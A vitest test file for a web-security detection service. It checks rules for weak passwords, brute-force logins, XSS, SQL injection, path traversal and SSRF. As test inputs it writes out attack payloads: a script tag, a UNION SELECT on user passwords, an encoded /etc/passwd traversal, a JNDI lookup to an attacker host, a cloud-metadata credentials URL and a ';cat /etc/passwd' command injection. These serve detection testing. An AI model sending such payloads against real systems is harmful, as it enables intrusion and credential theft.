import { beforeEach, describe, expect, it } from "vitest";
import type { PrismaClient } from "@prisma/client";
import { BUILTIN_RISK_RULES } from "../../../prisma/seed";
import {
  IngestEventSchema,
  SecuritySignalSchema,
  type IngestEvent,
  type SecuritySignal,
} from "../protocol";
import { parseHarToIngestEvents } from "../detector";
import { factCategory, factReview } from "../risk-review";
import { SlidingWindowStore, ingestEvents } from "../ingest";
import {
  BASIC_AUTH_MASK,
  WEAK_PASSWORD_MASK,
  WEAK_PASSWORD_SET,
  detectWebSecuritySignals,
  isWeakPassword,
} from "../websec";
import { getDataTypeLabel } from "../ui-types";
import { getGlossaryTerm } from "../glossary";

interface MockStore {
  assets: Array<Record<string, unknown>>;
  endpoints: Array<Record<string, unknown>>;
  sensitiveFields: Array<Record<string, unknown>>;
  riskRules: Array<Record<string, unknown>>;
  riskFacts: Array<Record<string, unknown>>;
  factEvidences: Array<Record<string, unknown>>;
  graphEdges: Array<Record<string, unknown>>;
  attackObservations: Array<Record<string, unknown>>;
  whitelists: Array<Record<string, unknown>>;
}

function createMockDb(): { db: PrismaClient; store: MockStore } {
  let seq = 0;
  const nextId = (prefix: string) => `${prefix}_${++seq}`;

  const store: MockStore = {
    assets: [],
    endpoints: [],
    sensitiveFields: [],
    riskRules: [],
    riskFacts: [],
    factEvidences: [],
    graphEdges: [],
    attackObservations: [],
    whitelists: [],
  };

  const mock = {
    attackObservation: {
      upsert: async ({ where, create }: { where: { id: string }; create: Record<string, unknown> }) => {
        const current = store.attackObservations.find((row) => row.id === where.id);
        if (current) return current;
        store.attackObservations.push(create);
        return create;
      },
    },
    asset: {
      findUnique: async ({ where }: { where: { host?: string; id?: string } }) =>
        store.assets.find((a) => (where.host ? a.host === where.host : a.id === where.id)) ??
        null,
      create: async ({ data }: { data: Record<string, unknown> }) => {
        const rec = { id: nextId("asset"), serviceName: null, owner: null, tags: [], ...data };
        store.assets.push(rec);
        return rec;
      },
      update: async ({ where, data }: { where: { id: string }; data: Record<string, unknown> }) => {
        const rec = store.assets.find((a) => a.id === where.id);
        if (!rec) throw new Error("Asset not found");
        Object.assign(rec, data);
        return rec;
      },
    },
    apiEndpoint: {
      findUnique: async ({
        where,
      }: {
        where: {
          id?: string;
          assetId_method_normalizedPath_observedPort?: {
            assetId: string;
            method: string;
            normalizedPath: string;
            observedPort: number;
          };
        };
      }) => {
        if (where.assetId_method_normalizedPath_observedPort) {
          const { assetId, method, normalizedPath, observedPort } = where.assetId_method_normalizedPath_observedPort;
          return (
            store.endpoints.find(
              (e) =>
                e.assetId === assetId &&
                e.method === method &&
                e.normalizedPath === normalizedPath &&
                e.observedPort === observedPort
            ) ?? null
          );
        }
        return store.endpoints.find((e) => e.id === where.id) ?? null;
      },
      create: async ({ data }: { data: Record<string, unknown> }) => {
        const rec = { id: nextId("ep"), ...data };
        store.endpoints.push(rec);
        return rec;
      },
      update: async ({ where, data }: { where: { id: string }; data: Record<string, unknown> }) => {
        const rec = store.endpoints.find((e) => e.id === where.id);
        if (!rec) throw new Error("Endpoint not found");
        Object.assign(rec, data);
        return rec;
      },
    },
    sensitiveField: {
      findUnique: async ({
        where,
      }: {
        where: {
          endpointId_direction_jsonPath_dataType: {
            endpointId: string;
            direction: string;
            jsonPath: string;
            dataType: string;
          };
        };
      }) => {
        const k = where.endpointId_direction_jsonPath_dataType;
        return (
          store.sensitiveFields.find(
            (f) =>
              f.endpointId === k.endpointId &&
              f.direction === k.direction &&
              f.jsonPath === k.jsonPath &&
              f.dataType === k.dataType
          ) ?? null
        );
      },
      create: async ({ data }: { data: Record<string, unknown> }) => {
        const rec = { id: nextId("sf"), ...data };
        store.sensitiveFields.push(rec);
        return rec;
      },
      update: async ({ where, data }: { where: { id: string }; data: Record<string, unknown> }) => {
        const rec = store.sensitiveFields.find((f) => f.id === where.id);
        if (!rec) throw new Error("SensitiveField not found");
        Object.assign(rec, data);
        return rec;
      },
    },
    riskRule: {
      findMany: async () => [...store.riskRules],
      upsert: async ({
        where,
        create,
        update,
      }: {
        where: { code: string };
        create: Record<string, unknown>;
        update: Record<string, unknown>;
      }) => {
        const existing = store.riskRules.find((r) => r.code === where.code);
        if (existing) {
          Object.assign(existing, update);
          return existing;
        }
        const rec = { id: nextId("rule"), ...create };
        store.riskRules.push(rec);
        return rec;
      },
    },
    riskFact: {
      findUnique: async ({
        where,
      }: {
        where: {
          assetId_endpointId_ruleId: {
            assetId: string;
            endpointId: string;
            ruleId: string;
          };
        };
      }) => {
        const k = where.assetId_endpointId_ruleId;
        return (
          store.riskFacts.find(
            (f) =>
              f.assetId === k.assetId &&
              f.endpointId === k.endpointId &&
              f.ruleId === k.ruleId
          ) ?? null
        );
      },
      create: async ({ data }: { data: Record<string, unknown> }) => {
        const rec = { id: nextId("fact"), assignee: null, resolutionNote: null, ...data };
        store.riskFacts.push(rec);
        return rec;
      },
      update: async ({ where, data }: { where: { id: string }; data: Record<string, unknown> }) => {
        const rec = store.riskFacts.find((f) => f.id === where.id);
        if (!rec) throw new Error("RiskFact not found");
        Object.assign(rec, data);
        return rec;
      },
    },
    factEvidence: {
      create: async ({ data }: { data: Record<string, unknown> }) => {
        const rec = { id: nextId("ev"), ...data };
        store.factEvidences.push(rec);
        return rec;
      },
      findMany: async ({ where }: { where: { factId: string } }) =>
        store.factEvidences
          .filter((e) => e.factId === where.factId)
          .sort((a, b) => (b.occurredAt as Date).getTime() - (a.occurredAt as Date).getTime()),
      deleteMany: async ({ where }: { where: { id: { in: string[] } } }) => {
        const toDelete = new Set(where.id.in);
        const before = store.factEvidences.length;
        store.factEvidences = store.factEvidences.filter((e) => !toDelete.has(e.id as string));
        return { count: before - store.factEvidences.length };
      },
    },
    graphEdge: {
      upsert: async ({
        where,
        create,
        update,
      }: {
        where: {
          fromType_fromId_relation_toType_toId: {
            fromType: string;
            fromId: string;
            relation: string;
            toType: string;
            toId: string;
          };
        };
        create: Record<string, unknown>;
        update: Record<string, unknown>;
      }) => {
        const k = where.fromType_fromId_relation_toType_toId;
        const existing = store.graphEdges.find(
          (e) =>
            e.fromType === k.fromType &&
            e.fromId === k.fromId &&
            e.relation === k.relation &&
            e.toType === k.toType &&
            e.toId === k.toId
        );
        if (existing) {
          const weightUpdate = update.weight as { increment?: number } | undefined;
          if (weightUpdate?.increment) {
            existing.weight = (existing.weight as number) + weightUpdate.increment;
          }
          existing.lastSeenAt = update.lastSeenAt;
          existing.metadataJson = update.metadataJson;
          return existing;
        }
        const rec = { id: nextId("edge"), ...create };
        store.graphEdges.push(rec);
        return rec;
      },
    },
    ingestWhitelist: {
      findMany: async () => [...store.whitelists],
    },
  };

  return { db: mock as unknown as PrismaClient, store };
}

function makeBaseEvent(overrides: Partial<IngestEvent> = {}): IngestEvent {
  return {
    occurredAt: "2026-12-06T15:00:00.000Z",
    host: "websec.demo.local",
    method: "POST",
    rawPath: "/api/v1/test",
    normalizedPath: "/api/v1/test",
    statusCode: 200,
    authType: "bearer",
    sourceIp: "192.168.10.22",
    actorHash: "act_websec_test",
    responseBytes: 256,
    idTokenSample: null,
    findings: [],
    securitySignals: [],
    maskedRequest: {
      queryKeys: [],
      headerKeys: [],
      maskedQuery: "",
      contentType: "application/json",
    },
    maskedResponseSnippet: '{"ok":true}',
    requestKeys: [],
    responseKeys: [],
    ...overrides,
  };
}

function getTriggeredRuleCodes(store: MockStore): string[] {
  const codeById = new Map(store.riskRules.map((r) => [r.id as string, r.code as string]));
  return store.riskFacts.map((f) => codeById.get(f.ruleId as string) ?? "UNKNOWN");
}

describe("Ocula V1.1 Web Security Rules & Signals", () => {
  let db: PrismaClient;
  let store: MockStore;
  let windowStore: SlidingWindowStore;

  beforeEach(() => {
    const created = createMockDb();
    db = created.db;
    store = created.store;
    windowStore = new SlidingWindowStore();
  });

  it("exposes 37 built-in risk rules and valid protocol schemas", () => {
    expect(BUILTIN_RISK_RULES).toHaveLength(37);
    expect(WEAK_PASSWORD_SET.size).toBeGreaterThanOrEqual(100);

    const expectedNewCodes = [
      "SIGNED_URL_LIFETIME", "SIGNED_URL_SCOPE", "CLOUD_ACCESS_SECRET",
      "BEHAVIOR_SURGE", "BEHAVIOR_RATE", "BEHAVIOR_DISTINCT", "BEHAVIOR_DORMANT", "BEHAVIOR_ANON", "BEHAVIOR_PAGED", "BEHAVIOR_DOWNLOAD",
      "WEAK_PASSWORD_LOGIN",
      "CLEARTEXT_BASIC_AUTH",
      "CLEARTEXT_PASSWORD_TRANSPORT",
      "LOGIN_BRUTE_FORCE_BURST",
      "XSS_ATTACK_DETECTED",
      "XSS_REFLECTED_CONFIRMED",
      "SQLI_ATTACK_DETECTED",
      "SQL_ERROR_RESPONSE_LEAK",
      "PATH_TRAVERSAL_OR_LFI",
      "CMD_INJECTION_OR_SSRF",
      "API_DOCS_REVIEW",
      "SENSITIVE_DEBUG_PATH_EXPOSED",
      "STACK_TRACE_LEAK",
    ];
    const seedCodes = new Set(BUILTIN_RISK_RULES.map((r) => r.code));
    for (const code of expectedNewCodes) {
      expect(seedCodes.has(code)).toBe(true);
    }

    const parsedEvent = IngestEventSchema.parse({
      occurredAt: "2026-12-06T15:00:00.000Z",
      host: "api.example.com",
      method: "get",
      rawPath: "/.env",
      normalizedPath: "/.env",
      statusCode: 200,
      authType: "none",
    });
    expect(parsedEvent.securitySignals).toEqual([]);

    const parsedSig = SecuritySignalSchema.parse({
      signalType: "weak_password",
      direction: "request_body",
      location: "$.password",
      sampleSnippet: WEAK_PASSWORD_MASK,
    });
    expect(parsedSig.signalType).toBe("weak_password");

    expect(getDataTypeLabel("weak_password")).toBe("弱口令");
    expect(getDataTypeLabel("xss_reflected")).toBe("疑似脚本回显");
    expect(getDataTypeLabel("sqli_payload")).toBe("SQL 注入");
    expect(getGlossaryTerm("xss_reflected").title).toBe("疑似脚本回显");
  });

  it("1. WEAK_PASSWORD_LOGIN: detects weak passwords with strict zero-plaintext storage", async () => {
    expect(isWeakPassword("Admin123")).toBe(true);
    expect(isWeakPassword("P@ssw0rd")).toBe(true);
    expect(isWeakPassword("Str0ng!Rand#9xQ2")).toBe(false);

    const rawWeakPass = "Admin888";
    const signals = detectWebSecuritySignals({
      method: "POST",
      rawPath: "/api/v1/login",
      requestBody: JSON.stringify({ username: "ops", password: rawWeakPass }),
      statusCode: 200,
      authType: "none",
    });

    expect(signals).toHaveLength(1);
    expect(signals[0]).toEqual({
      signalType: "weak_password",
      direction: "request_body",
      location: "$.password",
      sampleSnippet: WEAK_PASSWORD_MASK,
    });
    expect(JSON.stringify(signals)).not.toContain(rawWeakPass);

    // Even if an upstream agent mistakenly supplies raw weak password in sampleSnippet,
    // ingestEvents MUST overwrite it with ***(弱口令) before persisting FactEvidence.
    const maliciousUpstreamSignal: SecuritySignal = {
      signalType: "weak_password",
      direction: "request_body",
      location: "$.password",
      sampleSnippet: rawWeakPass,
    };

    await ingestEvents(
      [
        makeBaseEvent({
          rawPath: "/api/v1/login",
          normalizedPath: "/api/v1/login",
          authType: "none",
          securitySignals: [maliciousUpstreamSignal],
          requestKeys: ["$.username", "$.password"],
        }),
      ],
      { db, windowStore }
    );

    expect(getTriggeredRuleCodes(store)).toContain("WEAK_PASSWORD_LOGIN");
    expect(store.factEvidences).toHaveLength(1);

    const ev = store.factEvidences[0];
    expect(ev.matchedDataTypes).toContain("weak_password");
    expect(ev.matchedPaths).toContain("$.password");
    const serializedEvidence = JSON.stringify(ev);
    expect(serializedEvidence).toContain(WEAK_PASSWORD_MASK);
    expect(serializedEvidence).not.toContain(rawWeakPass);
  });

  it("2. CLEARTEXT_BASIC_AUTH: detects Basic Auth & weak password in Basic header without leaking raw base64", async () => {
    const rawBasicCred = Buffer.from("admin:123456", "utf8").toString("base64");
    const signals = detectWebSecuritySignals({
      method: "GET",
      rawPath: "/api/v1/admin/status",
      headers: [{ name: "Authorization", value: `Basic ${rawBasicCred}` }],
      statusCode: 200,
      authType: "basic",
    });

    const sigTypes = signals.map((s) => s.signalType);
    expect(sigTypes).toContain("cleartext_basic_auth");
    expect(sigTypes).toContain("weak_password");
    expect(JSON.stringify(signals)).not.toContain(rawBasicCred);
    expect(JSON.stringify(signals)).not.toContain("123456");

    await ingestEvents(
      [
        makeBaseEvent({
          method: "GET",
          rawPath: "/api/v1/admin/status",
          normalizedPath: "/api/v1/admin/status",
          authType: "basic",
          securitySignals: signals,
        }),
      ],
      { db, windowStore }
    );

    const codes = getTriggeredRuleCodes(store);
    expect(codes).toContain("CLEARTEXT_BASIC_AUTH");
    expect(codes).toContain("WEAK_PASSWORD_LOGIN");
    const allEvJson = JSON.stringify(store.factEvidences);
    expect(allEvJson).toContain(BASIC_AUTH_MASK);
    expect(allEvJson).not.toContain(rawBasicCred);
    expect(allEvJson).not.toContain("123456");
  });

  it("3. LOGIN_BRUTE_FORCE_BURST: triggers at >= 15 attempts within 60s on login/auth paths", async () => {
    const baseMs = Date.parse("2026-12-06T16:00:00.000Z");

    // 14 attempts -> must NOT trigger
    const batch14: IngestEvent[] = [];
    for (let i = 0; i < 14; i += 1) {
      batch14.push(
        makeBaseEvent({
          occurredAt: new Date(baseMs + i * 2000).toISOString(),
          method: "POST",
          rawPath: "/api/v1/auth/login",
          normalizedPath: "/api/v1/auth/login",
          statusCode: 401,
          authType: "none",
          sourceIp: "203.0.113.55",
          requestKeys: ["$.username", "$.password"],
        })
      );
    }
    await ingestEvents(batch14, { db, windowStore });
    expect(getTriggeredRuleCodes(store)).not.toContain("LOGIN_BRUTE_FORCE_BURST");

    // 15th attempt within 60s -> MUST trigger
    await ingestEvents(
      [
        makeBaseEvent({
          occurredAt: new Date(baseMs + 30_000).toISOString(),
          method: "POST",
          rawPath: "/api/v1/auth/login",
          normalizedPath: "/api/v1/auth/login",
          statusCode: 401,
          authType: "none",
          sourceIp: "203.0.113.55",
          requestKeys: ["$.username", "$.password"],
        }),
      ],
      { db, windowStore }
    );

    expect(getTriggeredRuleCodes(store)).toContain("LOGIN_BRUTE_FORCE_BURST");
    const bruteFact = store.riskFacts.find((f) => {
      const rule = store.riskRules.find((r) => r.id === f.ruleId);
      return rule?.code === "LOGIN_BRUTE_FORCE_BURST";
    });
    expect(bruteFact?.maxAffectedRecords).toBe(15);
  });

  it("4 & 5. XSS_ATTACK_DETECTED & XSS_REFLECTED_CONFIRMED: distinguishes escaped vs unescaped 200 reflection", async () => {
    const xssPayload = "<script>alert(1)</script>";

    // Case A: escaped in 200 response -> only xss_payload, NOT xss_reflected
    const escapedSignals = detectWebSecuritySignals({
      method: "GET",
      rawPath: "/api/v1/search",
      query: [{ name: "q", value: xssPayload }],
      responseBody: "<p>Search result: &lt;script&gt;alert(1)&lt;/script&gt;</p>",
      statusCode: 200,
    });
    expect(escapedSignals.map((s) => s.signalType)).toEqual(["xss_payload"]);

    for (const [responseBody,responseContentType] of [["<script>template</script>","text/html"],[JSON.stringify({q:xssPayload}),"application/json"]]) {
      const signals=detectWebSecuritySignals({method:"GET",rawPath:"/search",query:[{name:"q",value:xssPayload}],statusCode:200,responseBody,responseContentType});
      expect(signals.map(s=>s.signalType)).not.toContain("xss_reflected");
    }

    // Case B: reflected unescaped in 200 response -> BOTH xss_payload and xss_reflected
    const reflectedSignals = detectWebSecuritySignals({
      method: "GET",
      rawPath: "/api/v1/search",
      query: [{ name: "q", value: xssPayload }],
      responseBody: `<div>Result for ${xssPayload}</div>`,
      statusCode: 200,
    });
    expect(reflectedSignals.map((s) => s.signalType)).toContain("xss_payload");
    expect(reflectedSignals.map((s) => s.signalType)).toContain("xss_reflected");

    await ingestEvents(
      [
        makeBaseEvent({
          method: "GET",
          rawPath: "/api/v1/search",
          normalizedPath: "/api/v1/search",
          statusCode: 200,
          securitySignals: reflectedSignals,
        }),
      ],
      { db, windowStore }
    );

    const codes = getTriggeredRuleCodes(store);
    expect(codes).toContain("XSS_ATTACK_DETECTED");
    expect(codes).toContain("XSS_REFLECTED_CONFIRMED");
    expect(JSON.stringify(store.factEvidences)).toContain("不能证明脚本已执行");
  });

  it("keeps failed or ambiguous weak password attempts separate from potential business success", async () => {
    const event = makeBaseEvent({
      securitySignals: [{signalType:"weak_password",direction:"request_body",location:"$.password",sampleSnippet:WEAK_PASSWORD_MASK}],
      maskedResponseSnippet: JSON.stringify({code:0,msg:"未知参数",data:null}),
    });
    await ingestEvents([event], {db,windowStore});
    expect(store.riskFacts).toMatchObject([{status:"observing",title:expect.stringContaining("提示失败")}]);
    expect(store.attackObservations).toMatchObject([{ruleCode:"WEAK_PASSWORD_LOGIN",outcome:"attempt"}]);
    for (const maskedResponseSnippet of ['{"code":0}', '{"success":true}', '{"ok":false,"msg":"登录成功"}', '{"data":']) {
      await ingestEvents([{...event,maskedResponseSnippet}], {db,windowStore});
      expect(store.riskFacts).toMatchObject([{status:"observing"}]);
    }
    const success = {...event,maskedResponseSnippet:'{"success":true,"msg":"登录成功"}'};
    await ingestEvents([{...success,statusCode:403}], {db,windowStore});
    expect(store.riskFacts).toMatchObject([{status:"observing"}]);
    await ingestEvents([success,event], {db,windowStore});
    expect(store.riskFacts).toMatchObject([{status:"open",severity:"high",title:expect.stringContaining("待复核")}]);
    store.riskFacts[0].status="confirmed";
    await ingestEvents([event], {db,windowStore});
    expect(store.riskFacts).toMatchObject([{status:"confirmed",severity:"high"}]);
  });

  it("6 & 7. SQLI_ATTACK_DETECTED & SQL_ERROR_RESPONSE_LEAK: detects SQLi payload and DB error leak", async () => {
    const signals = detectWebSecuritySignals({
      method: "GET",
      rawPath: "/api/v1/orders",
      query: [{ name: "id", value: "1' UNION SELECT username,password FROM users--" }],
      responseBody:
        "You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version",
      statusCode: 500,
    });

    expect(signals.map((s) => s.signalType)).toContain("sqli_payload");
    expect(signals.map((s) => s.signalType)).toContain("sql_error_leak");

    await ingestEvents(
      [
        makeBaseEvent({
          method: "GET",
          rawPath: "/api/v1/orders",
          normalizedPath: "/api/v1/orders",
          statusCode: 500,
          securitySignals: signals,
        }),
      ],
      { db, windowStore }
    );

    const codes = getTriggeredRuleCodes(store);
    expect(codes).toContain("SQLI_ATTACK_DETECTED");
    expect(codes).toContain("SQL_ERROR_RESPONSE_LEAK");
    expect(JSON.stringify(store.factEvidences)).toContain("不能证明 SQL 注入成功");
    expect(store.riskFacts[codes.indexOf("SQLI_ATTACK_DETECTED")].status).toBe("observing");
    expect(store.riskFacts[codes.indexOf("SQL_ERROR_RESPONSE_LEAK")].status).toBe("open");
  });

  it("8. PATH_TRAVERSAL_OR_LFI: keeps a traversal attempt out of risk facts", async () => {
    const signals = detectWebSecuritySignals({
      method: "GET",
      rawPath: "/api/v1/files/download",
      query: [{ name: "file", value: "%2e%2e%2f%2e%2e%2fetc%2fpasswd" }],
      statusCode: 404,
    });

    expect(signals.map((s) => s.signalType)).toContain("path_traversal");

    await ingestEvents(
      [
        makeBaseEvent({
          method: "GET",
          rawPath: "/api/v1/files/download",
          normalizedPath: "/api/v1/files/download",
          statusCode: 404,
          securitySignals: signals,
        }),
      ],
      { db, windowStore }
    );

    expect(getTriggeredRuleCodes(store)).not.toContain("PATH_TRAVERSAL_OR_LFI");
    expect(store.attackObservations).toMatchObject([{ outcome: "attempt", httpStatus: 404 }]);
  });

  it("9. CMD_INJECTION_OR_SSRF: detects JNDI, cloud metadata SSRF, and command injection", async () => {
    const ssrfSignals = detectWebSecuritySignals({
      method: "POST",
      rawPath: "/api/v1/webhook/fetch",
      headers: [{ name: "X-Api-Version", value: "${jndi:ldap://attacker.invalid/a}" }],
      requestBody: JSON.stringify({
        url: "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
        host: "127.0.0.1; cat /etc/passwd",
      }),
      statusCode: 200,
    });

    const cmdHits = ssrfSignals.filter((s) => s.signalType === "cmd_injection_or_ssrf");
    expect(cmdHits.length).toBeGreaterThanOrEqual(2);
    expect(cmdHits.some((s) => s.location === "$.header.x-api-version")).toBe(true);
    expect(cmdHits.some((s) => s.location === "$.url")).toBe(true);

    await ingestEvents(
      [
        makeBaseEvent({
          rawPath: "/api/v1/webhook/fetch",
          normalizedPath: "/api/v1/webhook/fetch",
          securitySignals: ssrfSignals,
        }),
      ],
      { db, windowStore }
    );

    expect(getTriggeredRuleCodes(store)).toContain("CMD_INJECTION_OR_SSRF");
  });

  it("keeps SQL request signals as attempts across redirects and HTTP 200 without evidence of impact", async () => {
    const event = makeBaseEvent({
      statusCode: 301,
      maskedResponseSnippet: "<html>\r\n<head><title>301 Moved Permanently</title></head>\r\n<body><center><h1>301 Moved Permanently</h1></center><hr><center>nginx/1.26.0</center></body></html>",
      securitySignals: [{signalType:"sqli_payload",direction:"request_body",location:"$.code",sampleSnippet:"[masked]"}],
    });
    await ingestEvents([event], {db, windowStore});
    expect(store.riskFacts).toMatchObject([{status:"observing",severity:"low"}]);
    expect(store.attackObservations).toMatchObject([{outcome:"attempt",httpStatus:301}]);
    await ingestEvents([{...event, statusCode:200,maskedResponseSnippet:'{"ok":true}'}], {db, windowStore});
    expect(store.riskFacts).toMatchObject([{status:"observing",severity:"low",occurrenceCount:2}]);
    expect(store.attackObservations).toContainEqual(expect.objectContaining({outcome:"attempt",httpStatus:200}));
  });

  it("distinguishes a front-end HTML fallback from configuration data at a nested .env path", async () => {
    const path = "/blog/.env";
    const html = '<!DOCTYPE html><html lang="zh"><head><meta name="viewport"><link href="/_next/style.css"><script src="/_next/page.js"></script></head>';
    const event = makeBaseEvent({
      method:"GET", rawPath:path, normalizedPath:path, maskedResponseSnippet:html,
      securitySignals: [{signalType:"sensitive_debug_path",direction:"response_body",location:path,sampleSnippet:"HTTP 200 /.env"}],
    });
    await ingestEvents([event], {db, windowStore});
    expect(store.riskFacts).toMatchObject([{status:"observing",severity:"low"}]);
    await ingestEvents([{...event,maskedResponseSnippet:html+"\nAPP_ENV=production"}], {db, windowStore});
    expect(store.riskFacts).toMatchObject([{status:"open",severity:"high"}]);
    await ingestEvents([event], {db, windowStore});
    expect(store.riskFacts).toMatchObject([{status:"open",severity:"high"}]);
  });

  it("ignores Swagger UI assets from current and older detectors without suppressing other signals", async () => {
    for (const file of ["springfox.css", "springfox.js", "swagger-ui-standalone-preset.js", "assets/icon.png", "fonts/ui.WOFF2", "bundle%2Ejs?v=2"]) {
      const rawPath = "/service/swagger-ui/" + file;
      const signals = detectWebSecuritySignals({method:"GET", rawPath, statusCode:200});
      expect(signals.map(s=>s.signalType)).not.toContain("sensitive_debug_path");
      await ingestEvents([makeBaseEvent({method:"GET", rawPath, normalizedPath:rawPath, securitySignals:[
        {signalType:"sensitive_debug_path", direction:"response_body", location:rawPath, sampleSnippet:"HTTP 200"},
      ]})], {db,windowStore});
    }
    expect(store.riskFacts).toHaveLength(0);
    const rawPath = "/swagger-ui/springfox.js";
    await ingestEvents([makeBaseEvent({method:"GET", rawPath, normalizedPath:rawPath, securitySignals:[
      {signalType:"sensitive_debug_path",direction:"response_body",location:rawPath,sampleSnippet:"HTTP 200"},
      {signalType:"stack_trace_leak",direction:"response_body",location:"$.error",sampleSnippet:"Traceback"},
    ]})], {db,windowStore});
    expect(getTriggeredRuleCodes(store)).toEqual(["STACK_TRACE_LEAK"]);
    await ingestEvents([makeBaseEvent({method:"GET", rawPath, normalizedPath:rawPath, findings:[
      {direction:"response_body",jsonPath:"$raw",dataType:"private_key",level:"L4",matchedCount:1,maskedSample:"[redacted]"},
    ]})],{db,windowStore});
    expect(getTriggeredRuleCodes(store)).toContain("SECRET_KEY_RESPONSE_LEAK");
    expect(getTriggeredRuleCodes(store)).not.toContain("SENSITIVE_DEBUG_PATH_EXPOSED");
    expect(factReview({status:"confirmed",rule:{code:"SENSITIVE_DEBUG_PATH_EXPOSED"},endpoint:{normalizedPath:rawPath}}).reason).toContain("静态资源");
  });

  it("routes passive Swagger pages and spec paths to hardening, retaining independent configuration alerts", async () => {
    for(const rawPath of ["/app/swagger-ui/index.html","/swagger-ui.html","/v3/api-docs","/swagger.json","/swagger-ui/.env"]){
      const event=makeBaseEvent({method:"GET",rawPath,normalizedPath:rawPath});
      event.securitySignals=detectWebSecuritySignals({method:"GET",rawPath,statusCode:200});
      await ingestEvents([event],{db,windowStore});
    }
    expect(getTriggeredRuleCodes(store)).toEqual([...Array(4).fill("API_DOCS_REVIEW"),"SENSITIVE_DEBUG_PATH_EXPOSED"]);
    expect(store.riskFacts.slice(0,4).every(f=>f.severity==="low")).toBe(true);
    expect(factCategory("open","API_DOCS_REVIEW")).toBe("hardening");
  });

  it("10. SENSITIVE_DEBUG_PATH_EXPOSED: fires on 200 for /.env, /.git, /actuator, /swagger; skips 404", async () => {
    const env200 = detectWebSecuritySignals({
      method: "GET",
      rawPath: "/.env",
      statusCode: 200,
      responseBody: "APP_ENV=production",
    });
    expect(env200.map((s) => s.signalType)).toContain("sensitive_debug_path");

    const env404 = detectWebSecuritySignals({
      method: "GET",
      rawPath: "/.env",
      statusCode: 404,
      responseBody: "Not Found",
    });
    expect(env404.map((s) => s.signalType)).not.toContain("sensitive_debug_path");

    const actuator200 = detectWebSecuritySignals({
      method: "GET",
      rawPath: "/actuator/env",
      statusCode: 200,
    });
    expect(actuator200.map((s) => s.signalType)).toContain("sensitive_debug_path");

    const swagger200 = detectWebSecuritySignals({
      method: "GET",
      rawPath: "/swagger-ui.html",
      statusCode: 200,
    });
    expect(swagger200.map((s) => s.signalType)).toContain("sensitive_debug_path");

    await ingestEvents(
      [
        makeBaseEvent({
          method: "GET",
          rawPath: "/.env",
          normalizedPath: "/.env",
          statusCode: 200,
          securitySignals: env200,
        }),
      ],
      { db, windowStore }
    );

    expect(getTriggeredRuleCodes(store)).toContain("SENSITIVE_DEBUG_PATH_EXPOSED");
  });

  it.each([404,405,500])("observes a short Spring %i page but keeps real stack frames actionable", async (statusCode) => {
    const sampleSnippet = "<html><body><h1>Whitelabel Error Page</h1><p>This application has no explicit mapping ";
    const event = makeBaseEvent({
      method:"GET", statusCode, responseBytes:275, maskedResponseSnippet:"",
      securitySignals:[{signalType:"stack_trace_leak",direction:"response_body",location:"$raw",sampleSnippet}],
    });
    const responseBody=sampleSnippet+"for /error</p>There was an unexpected error</body></html>";
    expect(detectWebSecuritySignals({method:"GET",rawPath:"/demo",statusCode,responseBody})
      .some(s=>s.signalType==="stack_trace_leak")).toBe(false);
    await ingestEvents([event], {db, windowStore});
    expect(store.riskFacts).toMatchObject([{status:"observing",severity:"low"}]);
    expect(store.factEvidences[0].matchedDataTypes).toEqual(["stack_trace_leak"]);
    await ingestEvents([{...event,maskedResponseSnippet:sampleSnippet+"<pre>at app.Foo.run(Foo.java:24)</pre>"}], {db, windowStore});
    expect(store.riskFacts).toMatchObject([{status:"open",severity:"medium"}]);
    expect(store.factEvidences[1].maskedRequestJson).toMatchObject({riskReview:{reason:expect.stringContaining("源文件与行号")}});
    await ingestEvents([event], {db, windowStore});
    expect(store.riskFacts).toMatchObject([{status:"open",severity:"medium"}]);
  });

  it("11. STACK_TRACE_LEAK: detects Python/Java/Node/Go stack traces in response body", async () => {
    const pyTrace = [
      "Traceback (most recent call last):",
      '  File "/app/server.py", line 42, in handle',
      "    raise ValueError('boom')",
    ].join("\n");

    const signals = detectWebSecuritySignals({
      method: "GET",
      rawPath: "/api/v1/report",
      statusCode: 500,
      responseBody: pyTrace,
    });

    expect(signals.map((s) => s.signalType)).toContain("stack_trace_leak");

    await ingestEvents(
      [
        makeBaseEvent({
          method: "GET",
          rawPath: "/api/v1/report",
          normalizedPath: "/api/v1/report",
          statusCode: 500,
          securitySignals: signals,
        }),
      ],
      { db, windowStore }
    );

    expect(getTriggeredRuleCodes(store)).toContain("STACK_TRACE_LEAK");
    const ev = store.factEvidences[0];
    expect(ev.matchedDataTypes).toContain("stack_trace_leak");
    expect(ev.matchedPaths).toContain("$.response_body");
  });

  it("integrates detectWebSecuritySignals inside parseHarToIngestEvents with zero weak-password leakage", () => {
    const rawWeakPass = "qwerty123";
    const har = {
      log: {
        version: "1.2",
        entries: [
          {
            startedDateTime: "2026-12-06T15:30:00.000Z",
            serverIPAddress: "10.0.1.9",
            request: {
              method: "POST",
              url: "https://app.corp.local/api/login?next=%3Cscript%3Ealert(1)%3C%2Fscript%3E",
              headers: [{ name: "Content-Type", value: "application/json" }],
              postData: {
                mimeType: "application/json",
                text: JSON.stringify({ username: "alice", password: rawWeakPass }),
              },
            },
            response: {
              status: 200,
              bodySize: 64,
              content: {
                size: 64,
                mimeType: "text/html",
                text: "<html>Redirect <script>alert(1)</script></html>",
              },
            },
          },
        ],
      },
    };

    const events = parseHarToIngestEvents(har);
    expect(events).toHaveLength(1);
    const sigTypes = events[0].securitySignals.map((s) => s.signalType);
    expect(sigTypes).toContain("weak_password");
    expect(sigTypes).toContain("xss_payload");
    expect(sigTypes).toContain("xss_reflected");

    const { ephemeralRaw, ...persisted } = events[0];
    void ephemeralRaw;
    expect(JSON.stringify(persisted)).not.toContain(rawWeakPass);
    expect(JSON.stringify(persisted)).toContain(WEAK_PASSWORD_MASK);
  });
});
